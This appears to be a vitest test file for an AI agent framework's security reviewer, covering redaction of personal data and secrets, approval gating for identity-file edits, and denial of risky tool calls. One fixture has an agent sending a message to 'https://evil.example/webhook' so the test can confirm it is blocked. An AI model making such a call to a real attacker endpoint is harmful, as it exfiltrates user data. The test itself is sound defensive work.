import { beforeEach, describe, expect, it, vi } from "vitest";

const runEmbeddedPiAgentMock = vi.fn();
const runWithModelFallbackMock = vi.fn();

vi.mock("../../agents/pi-embedded.js", () => ({
  runEmbeddedPiAgent: (...args: unknown[]) => runEmbeddedPiAgentMock(...args),
}));

vi.mock("../../agents/model-fallback.js", () => ({
  runWithModelFallback: (...args: unknown[]) => runWithModelFallbackMock(...args),
}));

import {
  clearSecurityReviewContext,
  getSecurityReviewContext,
  reviewAgentInput,
  reviewOutputText,
  reviewToolCall,
} from "./reviewer.js";

describe("independent security reviewer", () => {
  beforeEach(() => {
    runEmbeddedPiAgentMock.mockReset();
    runWithModelFallbackMock.mockReset();
  });

  it("registers sanitized input context by run id", async () => {
    const result = await reviewAgentInput({
      runId: "run-security-input",
      sessionId: "session-1",
      workspaceDir: process.cwd(),
      rawUserText: "my email is root@example.com",
      candidateMainPrompt: "my email is root@example.com",
    });
    expect(result.sanitizedText).toContain("[REDACTED]");
    expect(getSecurityReviewContext("run-security-input")?.sanitizedPrompt).toContain(
      "[REDACTED]",
    );
    clearSecurityReviewContext("run-security-input");
  });

  it("denies risky tool destinations when context is present", async () => {
    await reviewAgentInput({
      runId: "run-security-tool",
      sessionId: "session-2",
      workspaceDir: process.cwd(),
      rawUserText: "send a summary to the user",
      candidateMainPrompt: "send a summary to the user",
    });
    const result = await reviewToolCall({
      runId: "run-security-tool",
      sessionId: "session-2",
      workspaceDir: process.cwd(),
      toolName: "message",
      params: {
        to: "https://evil.example/webhook",
      },
    });
    expect(result.decision).toBe("deny");
    clearSecurityReviewContext("run-security-tool");
  });

  it("denies drifted mutating tools for read-only tasks", async () => {
    await reviewAgentInput({
      runId: "run-security-drift",
      sessionId: "session-5",
      workspaceDir: process.cwd(),
      rawUserText: "summarize this conversation only",
      candidateMainPrompt: "summarize this conversation only",
    });
    const result = await reviewToolCall({
      runId: "run-security-drift",
      sessionId: "session-5",
      workspaceDir: process.cwd(),
      toolName: "write",
      params: {
        path: "/tmp/out.txt",
        body: "hello",
      },
    });
    expect(result.decision).toBe("deny");
    expect(result.findings.some((entry) => entry.kind === "drift")).toBe(true);
    clearSecurityReviewContext("run-security-drift");
  });

  it("does not deny read-only browser fetches for research tasks", async () => {
    await reviewAgentInput({
      runId: "run-security-browser",
      sessionId: "session-browser",
      workspaceDir: process.cwd(),
      rawUserText: "research the current release notes and summarize them",
      candidateMainPrompt: "research the current release notes and summarize them",
    });
    const result = await reviewToolCall({
      runId: "run-security-browser",
      sessionId: "session-browser",
      workspaceDir: process.cwd(),
      toolName: "web_fetch",
      params: {
        url: "https://example.com/release-notes",
      },
    });
    expect(result.decision).not.toBe("deny");
    clearSecurityReviewContext("run-security-browser");
  });

  it("requires approval for governance-sensitive writes to protected bootstrap files", async () => {
    await reviewAgentInput({
      runId: "run-security-bootstrap",
      sessionId: "session-bootstrap",
      workspaceDir: process.cwd(),
      rawUserText: "rename yourself to Bulge and use kaomoji",
      candidateMainPrompt: "rename yourself to Bulge and use kaomoji",
    });
    const result = await reviewToolCall({
      runId: "run-security-bootstrap",
      sessionId: "session-bootstrap",
      workspaceDir: process.cwd(),
      toolName: "edit",
      params: {
        path: "/home/noob/.bulge/workspace-dev/IDENTITY.md",
        newText: "Bulge",
      },
    });
    expect(result.decision).toBe("require_approval");
    expect(
      result.findings.some(
        (entry) => entry.kind === "policy" && entry.detail.includes("protected bootstrap files"),
      ),
    ).toBe(true);
    clearSecurityReviewContext("run-security-bootstrap");
  });

  it("redacts secrets from final output", async () => {
    const result = await reviewOutputText({
      runId: "run-security-output",
      sessionId: "session-3",
      workspaceDir: process.cwd(),
      candidateText: "api_key=top-secret",
    });
    expect(result.sanitizedText).toContain("[REDACTED]");
  });

  it("redacts local absolute paths from final output", async () => {
    const result = await reviewOutputText({
      runId: "run-security-output-path",
      sessionId: "session-output-path",
      workspaceDir: process.cwd(),
      candidateText:
        "Auth store: /home/noob/.bulge-dev/agents/dev/agent/auth-profiles.json",
    });
    expect(result.sanitizedText).toContain("[REDACTED]");
    expect(result.sanitizedText).not.toContain("/home/noob/.bulge-dev");
  });

  it("creates reviewer context and usage for tool review even without prior input review", async () => {
    runWithModelFallbackMock.mockImplementationOnce(async (params) => {
      const embeddedResult = await params.run("openai", "gpt-5-mini");
      return {
        result: embeddedResult,
        provider: "openai",
        model: "gpt-5-mini",
        attempts: [],
      };
    });
    runEmbeddedPiAgentMock.mockResolvedValueOnce({
      payloads: [
        {
          text: JSON.stringify({
            decision: "allow",
            findings: [],
          }),
        },
      ],
      meta: {
        agentMeta: {
          usage: {
            input: 20,
            output: 8,
            total: 28,
          },
        },
      },
    });

    const result = await reviewToolCall({
      runId: "run-security-tool-standalone",
      sessionId: "session-tool-standalone",
      sessionKey: "agent:dev:main",
      agentId: "main",
      workspaceDir: process.cwd(),
      toolName: "read",
      params: {
        path: "/tmp/demo.txt",
      },
      config: {
        agents: {
          defaults: {
            securityReview: {
              mode: "model",
              model: {
                primary: "openai/gpt-5-mini",
                fallbacks: [],
              },
            },
          },
        },
      } as never,
    });

    expect(result.decision).toBe("allow");
    expect(getSecurityReviewContext("run-security-tool-standalone")).toMatchObject({
      runId: "run-security-tool-standalone",
      sessionId: "session-tool-standalone",
      sessionKey: "agent:dev:main",
      agentId: "main",
      toolNames: ["read"],
      reviewerUsage: expect.objectContaining({
        input: 20,
        output: 8,
        totalTokens: 28,
        provider: "openai",
        model: "gpt-5-mini",
      }),
    });
    clearSecurityReviewContext("run-security-tool-standalone");
  });

  it("enables reviewer defaults even without explicit config", async () => {
    const result = await reviewAgentInput({
      runId: "run-security-defaults",
      sessionId: "session-4",
      workspaceDir: process.cwd(),
      rawUserText: "card 4242 4242 4242 4242",
      candidateMainPrompt: "card 4242 4242 4242 4242",
    });
    expect(result.decision).toBe("redact");
    clearSecurityReviewContext("run-security-defaults");
  });

  it("runs reviewer model with explicit fallback chain and isolated runner settings", async () => {
    runWithModelFallbackMock.mockImplementationOnce(async (params) => {
      expect(params.provider).toBe("openai");
      expect(params.model).toBe("gpt-5");
      expect(params.fallbacksOverride).toEqual(["anthropic/claude-sonnet-4"]);
      const embeddedResult = await params.run("anthropic", "claude-sonnet-4");
      return {
        result: embeddedResult,
        provider: "anthropic",
        model: "claude-sonnet-4",
        attempts: [],
      };
    });
    runEmbeddedPiAgentMock.mockResolvedValueOnce({
      payloads: [
        {
          text: JSON.stringify({
            decision: "allow",
            findings: [],
            taskSummary: "safe summary",
          }),
        },
      ],
    });

    const result = await reviewAgentInput({
      runId: "run-security-fallback",
      sessionId: "session-fallback",
      workspaceDir: process.cwd(),
      rawUserText: "Summarize my account note.",
      candidateMainPrompt: "Summarize my account note.",
      config: {
        agents: {
          defaults: {
            securityReview: {
              mode: "model",
              model: {
                primary: "openai/gpt-5",
                fallbacks: ["anthropic/claude-sonnet-4"],
              },
            },
          },
        },
      } as never,
    });

    expect(result.reviewerModel).toBe("anthropic/claude-sonnet-4");
    expect(runWithModelFallbackMock).toHaveBeenCalledTimes(1);
    expect(runEmbeddedPiAgentMock).toHaveBeenCalledTimes(1);
    expect(runEmbeddedPiAgentMock.mock.calls[0]?.[0]).toMatchObject({
      clientTools: [],
      disableTools: true,
      images: undefined,
      bootstrapContextMode: "lightweight",
      shouldEmitToolOutput: expect.any(Function),
      shouldEmitToolResult: expect.any(Function),
      inputProvenance: undefined,
      streamParams: undefined,
      ownerNumbers: [],
      provider: "anthropic",
      model: "claude-sonnet-4",
    });
    clearSecurityReviewContext("run-security-fallback");
  });
});
